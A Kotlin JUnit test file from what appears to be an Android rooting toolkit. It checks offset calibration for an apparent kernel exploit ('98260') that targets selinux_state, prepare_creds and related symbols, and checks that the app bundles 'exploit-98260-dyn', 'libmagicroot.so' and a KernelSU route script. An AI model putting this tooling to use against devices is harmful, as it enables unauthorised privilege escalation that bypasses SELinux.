package com.extractkit.app

import org.junit.Assert.assertTrue
import org.junit.Test

class DynAdaptTest {
    @Test fun `98260 profile fields are computed from local symbols and BL sites`() {
        val syms = mapOf(
            "selinux_state" to -274702803456L, "root_user" to -274709280296L,
            "init_user_ns" to -274709280952L, "init_groups" to -274709275400L,
            "init_ucounts" to -274709274008L, "do_timer_create" to -274739753392L,
            "copy_process" to -274742021552L, "prepare_creds" to -274742681308L,
            "kmem_cache_alloc" to -274741685456L, "kmem_cache_alloc_node" to -274741682356L)
        val base = -274743689216L
        val kern = ByteArray(0x400000)
        fun bl(pc: Long, target: Long) {
            val off = (pc - base).toInt()
            val imm = ((target - pc) / 4).toInt() and 0x03FFFFFF
            val w = 0x94000000.toInt() or imm
            kern[off] = (w and 0xFF).toByte(); kern[off+1] = ((w shr 8) and 0xFF).toByte()
            kern[off+2] = ((w shr 16) and 0xFF).toByte(); kern[off+3] = ((w shr 24) and 0xFF).toByte()
        }
        bl(-274739753388L, syms.getValue("kmem_cache_alloc"))
        bl(-274742021548L, syms.getValue("kmem_cache_alloc_node"))
        bl(-274742681304L, syms.getValue("kmem_cache_alloc"))
        val g = M6Calib.generate98260("test-6.1.157", kern, syms, base)
        val text = g.first ?: org.junit.Assert.fail(g.second)
        assertTrue((""+text).contains("\"release\":\"test-6.1.157\""))
        assertTrue((""+text).contains("\"timer_site\":0xffffffc0083c0e58"))
        assertTrue((""+text).contains("\"timer_low21\":0x1c0e58"))
        assertTrue((""+text).contains("\"task_site\":0xffffffc008197258"))
        assertTrue((""+text).contains("\"cred_low21\":0xf612c"))
        assertTrue((""+text).contains("\"selinux_state\":0xffffffc00a6fde00"))
    }

    @Test fun `dynamic 98260 artifacts are bundled`() {
        val names = M6Runner.BUNDLED_NAMES
        assertTrue(names.any { it == "exploit-98260-dyn" })
        assertTrue(names.any { it == "libmagicroot.so" })
        assertTrue(names.any { it == "route98260-dyn.sh" })
    }

    @Test fun `dynamic route only accepts proc modules success`() {
        val text = java.io.File(System.getProperty("user.dir")!! + "/src/main/assets/payload/m6/scripts/route98260-dyn.sh").readText()
        assertTrue((""+text).contains("mod_live kernelsu"))
        assertTrue((""+text).contains("fail no_kernelsu_module"))
        assertTrue((""+text).contains("CVE98260_PROFILE"))
    }

    @Test fun `runtime profile loader prefers env JSON`() {
        val text = java.io.File(System.getProperty("user.dir") + "/../../analysis/dynadapt-20261222/build-test/src/kernel_profile.h").readText()
        assertTrue((""+text).contains("CVE98260_PROFILE"))
        assertTrue((""+text).contains("ek_profile_load_file"))
    }
}
